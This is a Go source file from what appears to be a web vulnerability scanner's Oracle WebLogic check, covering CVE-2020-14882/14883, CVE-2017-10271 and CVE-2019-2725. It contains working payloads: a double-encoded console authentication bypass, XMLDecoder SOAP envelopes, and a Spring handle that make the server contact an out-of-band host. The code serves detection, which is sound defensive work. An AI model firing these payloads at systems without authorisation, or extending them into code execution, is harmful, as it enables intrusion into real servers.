package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WebLogic{}) }

const (
	ruleWebLogicConsole = "app.weblogic.cve-2020-14882"
	ruleWebLogicWSAT    = "app.weblogic.cve-2017-10271"
	ruleWebLogicHandle  = "app.weblogic.cve-2020-14883"
	ruleWebLogicAsync   = "app.weblogic.cve-2019-2725"
)

// weblogicConsole is the console's portal reached through a
// double-encoded ../ from its unprotected /css/ resources.
const weblogicConsole = "/console/css/%252e%252e%252fconsole.portal"

// WebLogic checks Oracle WebLogic Server for two flaws exploited widely,
// without credentials:
//
//   - CVE-2020-14882 (10.3.6 to 14.1.1, before the October 2020 patches):
//     the administration console's portal is reached through
//     /console/css/%252e%252e%252f, past its authentication; with
//     CVE-2020-14883 that runs code. The probe asks for the console's home
//     page that way (twice: the first answer sets the session): its title
//     and Log Out link are the finding. It reads the page; nothing changes.
//   - CVE-2017-10271 (10.3.6, 12.1.3, 12.2.1.1, 12.2.1.2, before the
//     October 2017 patches): wls-wsat decodes a SOAP header's WorkContext
//     with java.beans.XMLDecoder, which runs what it describes. The probe
//     describes java.net.InetAddress.getByName(<--oob host>): the lookup
//     is certain. Without --oob, a fault that doesn't name the patch's
//     "invalid element" is firm. Nothing else runs.
//
// With --oob, two more, each the server fetching a URL on the out-of-band
// host (what it fetches isn't a configuration it can use, so nothing more
// runs):
//
//   - CVE-2020-14883: past the console bypass, the portal builds the class
//     a handle parameter names; Spring's FileSystemXmlApplicationContext
//     loads its configuration from the URL it's given.
//   - CVE-2019-2725 (10.3.6, 12.1.3, before the April 2019 patch): the
//     _async service decodes the same XMLDecoder WorkContext as wls-wsat,
//     past the October 2017 patch; it describes new URL(...).openStream().
//
// It runs on WebLogic (its console's login page, or a WebLogic header or
// error page). Validated on 10.3.6 and 12.2.1.3 in test/labs/weblogic.
type WebLogic struct{}

func (WebLogic) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.weblogic",
		Name: "Oracle WebLogic console bypass and wls-wsat XMLDecoder (CVE-2020-14882, CVE-2017-10271)",
		Description: "On WebLogic, asks for the console's home page through /console/css/%252e%252e%252f (served " +
			"signed in: CVE-2020-14882), and sends wls-wsat a WorkContext whose XMLDecoder looks up a host (the --oob " +
			"host: CVE-2017-10271). Reads a page and makes a DNS lookup; nothing else runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "weblogic", "java", "rce", "auth", "oob"},
		Rules:         []string{ruleWebLogicConsole, ruleWebLogicWSAT, ruleWebLogicHandle, ruleWebLogicAsync},
	}
}

func (WebLogic) Run(ctx context.Context, env *engine.Env) error {
	weblogic := false
	for _, ex := range pages(env) {
		if strings.Contains(ex.Response.Header.Get("Server"), "WebLogic") || bytes.Contains(ex.Body, []byte("WebLogic Server")) ||
			bytes.Contains(ex.Body, []byte("Error 404--Not Found")) {
			weblogic = true
			break
		}
	}
	if !weblogic {
		login, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/console/login/LoginForm.jsp"}).String())
		if err != nil || !bytes.Contains(login.Body, []byte("WebLogic")) {
			return nil
		}
	}
	weblogicConsoleBypass(ctx, env)
	weblogicWSAT(ctx, env)
	weblogicAsync(ctx, env)
	return nil
}

// weblogicConsoleBypass asks for the console's home page through the
// double-encoded path, carrying the session the first answer sets.
func weblogicConsoleBypass(ctx context.Context, env *engine.Env) {
	origin := env.Target.Scheme + "://" + env.Target.Host
	get := func(rawPath string, cookies []*http.Cookie) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, origin+"/", nil)
		if err != nil {
			return nil
		}
		path, query, _ := strings.Cut(rawPath, "?")
		req.URL.Opaque, req.URL.RawQuery = path, query // sent as written
		for _, c := range cookies {
			req.AddCookie(c)
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	first := get(weblogicConsole, nil)
	if first == nil || strings.Contains(first.Response.Header.Get("Location"), "LoginForm") {
		return // sent to sign in: not bypassed
	}
	home := weblogicConsole + "?_nfpb=true&_pageLabel=HomePage1"
	ex := get(home, first.Response.Cookies())
	if ex == nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("WLS Console")) ||
		!bytes.Contains(ex.Body, []byte("Log Out")) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = home
	ev.Highlight = "Log Out"
	ev.Data = map[string]string{"shown": "the administration console's home page, signed in (its Log Out link), " +
		"served through /console/css/%252e%252e%252f without credentials"}
	env.Emit(finding.Finding{RuleID: ruleWebLogicConsole, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: origin + "/console/css/", Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
		Evidence: ev})

	// CVE-2020-14883, with --oob: a handle that fetches a URL. The portal
	// takes it on the request after the one that sets the session.
	sent := &inject.OOBProbe{}
	var payload string
	loc := finding.Location{URL: origin + "/console/css/", Method: http.MethodGet, Parameter: "handle", ParameterIn: "query"}
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleWebLogicHandle, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"shown": "the console, reached past its " +
				"authentication, built the handle's class (Spring's FileSystemXmlApplicationContext), which fetched its " +
				"configuration from the out-of-band host: a configuration there runs code"})}, true
	})
	if !ok {
		return
	}
	fresh := get(weblogicConsole, nil)
	if fresh == nil {
		return
	}
	payload = weblogicConsole + "?_nfpb=true&_pageLabel=&handle=" +
		"com.bea.core.repackaged.springframework.context.support.FileSystemXmlApplicationContext(%22http://" + host + "/yawast.xml%22)"
	if r := get(payload, fresh.Response.Cookies()); r != nil {
		sent.Sent(r)
	}
}

// weblogicAsync sends the _async service, with --oob, an XMLDecoder
// WorkContext that fetches a URL on the out-of-band host (CVE-2019-2725).
func weblogicAsync(ctx context.Context, env *engine.Env) {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/_async/AsyncResponseService"}).String()
	probe, err := env.HTTP.Get(ctx, endpoint)
	if err != nil || probe.Response.StatusCode != http.StatusOK {
		return // no _async service
	}
	sent := &inject.OOBProbe{}
	var payload string
	loc := finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "WorkContext", ParameterIn: "body"}
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleWebLogicAsync, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"shown": "the _async service decoded the " +
				"WorkContext with XMLDecoder, which fetched a URL on the out-of-band host as it described"})}, true
	})
	if !ok {
		return
	}
	payload = `<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:wsa="http://www.w3.org/2005/08/addressing" ` +
		`xmlns:asy="http://www.bea.com/async/AsyncResponseService"><soapenv:Header><wsa:Action>yawast</wsa:Action>` +
		`<wsa:RelatesTo>yawast</wsa:RelatesTo><work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">` +
		`<java version="1.4.0" class="java.beans.XMLDecoder"><void class="java.net.URL"><string>http://` + host +
		`/yawast</string><void method="openStream"/></void></java></work:WorkContext></soapenv:Header>` +
		`<soapenv:Body><asy:onAsyncDelivery/></soapenv:Body></soapenv:Envelope>`
	if r := wsatPost(ctx, env, endpoint, payload); r != nil {
		sent.Sent(r)
	}
}

// wsatEnvelope is a SOAP request whose WorkContext XMLDecoder calls
// InetAddress.getByName(host).
func wsatEnvelope(host string) string {
	return `<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Header>` +
		`<work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/"><java version="1.4.0" class="java.beans.XMLDecoder">` +
		`<void class="java.net.InetAddress" method="getByName"><string>` + host + `</string></void>` +
		`</java></work:WorkContext></soapenv:Header><soapenv:Body/></soapenv:Envelope>`
}

func wsatPost(ctx context.Context, env *engine.Env, endpoint, body string) *httpx.Exchange {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "text/xml")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

// weblogicWSAT sends wls-wsat the XMLDecoder lookup.
func weblogicWSAT(ctx context.Context, env *engine.Env) {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/wls-wsat/CoordinatorPortType"}).String()
	// A host under .invalid first: nothing is looked up, and the answer
	// says whether the patch refuses the element.
	ex := wsatPost(ctx, env, endpoint, wsatEnvelope("yawast.invalid"))
	if ex == nil || !bytes.Contains(ex.Body, []byte("faultstring")) || bytes.Contains(bytes.ToLower(ex.Body), []byte("invalid element")) {
		return // no wls-wsat, or patched
	}
	loc := finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "WorkContext", ParameterIn: "body"}
	if env.Settings.OOB != nil {
		sent := &inject.OOBProbe{}
		var payload string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{RuleID: ruleWebLogicWSAT, Confidence: finding.ConfidenceCertain, Location: loc,
				Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{
					"call": "java.net.InetAddress.getByName, described in the WorkContext and run by XMLDecoder",
				})}, true
		})
		if ok {
			payload = wsatEnvelope(host)
			sent.Sent(wsatPost(ctx, env, endpoint, payload))
			return // the lookup reports it
		}
	}
	ev := ex.Evidence()
	ev.Payload = wsatEnvelope("yawast.invalid")
	ev.Highlight = "faultstring"
	ev.Data = map[string]string{"shown": "wls-wsat took an XMLDecoder WorkContext with a <void> call, which the " +
		"October 2017 patch refuses (\"invalid element\")", "note": "--oob confirms it, with a DNS lookup XMLDecoder makes"}
	env.Emit(finding.Finding{RuleID: ruleWebLogicWSAT, Confidence: finding.ConfidenceFirm, Location: loc, Evidence: ev})
}
